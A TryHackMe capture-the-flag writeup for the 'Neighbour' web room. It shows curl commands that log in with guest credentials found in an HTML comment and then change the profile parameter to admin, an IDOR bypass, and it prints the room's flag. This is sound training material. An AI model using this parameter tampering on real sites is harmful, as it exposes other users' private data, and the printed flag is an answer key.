# Neighbour — TryHackMe Writeup

**Challenge:** Neighbour  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/neighbour](https://tryhackme.com/room/neighbour)  
**Target OS:** Linux  
**Solver:** zham

**Flags:**
- Flag: `flag{66be95c478473d91a5358f2440c7af1f}`

---

## Description

"Check out our new cloud service, Authentication Anywhere. Can you find other user's secrets?"

A web challenge focused on **IDOR (Insecure Direct Object Reference)**. The app has a login page and a profile page. The goal is to access the admin's profile page while logged in as a guest.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `curl`

---

## Step 1: Explore the Web App

```bash
curl http://10.48.140.192
```

**Result:**
A login page. Hidden in the HTML comments:
```html
<!-- use guest:guest credentials until registration is fixed. "admin" user account is off limits!!!!! -->
```

✅ **Guest credentials found:** `guest:guest`

---

## Step 2: Login as Guest

```bash
curl -s -c cookies.txt -X POST http://10.48.140.192/index.php \
  -d "username=guest&password=guest" -L
```

**Result:**
```
Hi, guest. Welcome to our site. Try not to peep your neighbor's profile.
```

Login successful. The session cookie is saved in `cookies.txt`. Also noted the redirect goes to `profile.php?user=guest` — the parameter is `user`.

---

## Step 3: Access Admin Profile (IDOR)

Change the `user` parameter from `guest` to `admin`:

```bash
curl -s -b cookies.txt "http://10.48.140.192/profile.php?user=admin"
```

**Result:**
```
Hi, admin. Welcome to your site. The flag is: flag{66be95c478473d91a5358f2440c7af1f}
```

✅ **Flag: `flag{66be95c478473d91a5358f2440c7af1f}`**

**Why this works:** The app uses the `user` parameter in the URL to determine which profile to display. It never checks if the logged-in user is allowed to view that profile — a classic IDOR vulnerability.

---

## Mistakes Made

### ❌ Used `?username=admin` instead of `?user=admin`
First tried `profile.php?username=admin` which returned a PHP warning — `Undefined array key "user"`. The correct parameter name `user` was revealed by checking the redirect URL after login: `profile.php?user=guest`.

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag | Admin profile page `profile.php?user=admin` | `flag{66be95c478473d91a5358f2440c7af1f}` |

---

## Attack Chain Summary

```
curl http://10.48.140.192 → login page with guest:guest in HTML comment
   ↓
Login as guest → session cookie saved, redirect to profile.php?user=guest
   ↓
Change ?user=guest to ?user=admin → admin profile with flag
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl` | Send HTTP requests, save and reuse session cookies |

---

## Key Takeaways

1. **Always read HTML source and comments** — credentials and hints are often hidden there
2. **Check redirect URLs** — the redirect to `profile.php?user=guest` revealed the correct parameter name
3. **IDOR is about missing authorization** — the app authenticated the user but never checked if they were authorized to view another user's profile
4. **Parameter names matter** — `username` and `user` are different; always verify the exact parameter from the app's own responses
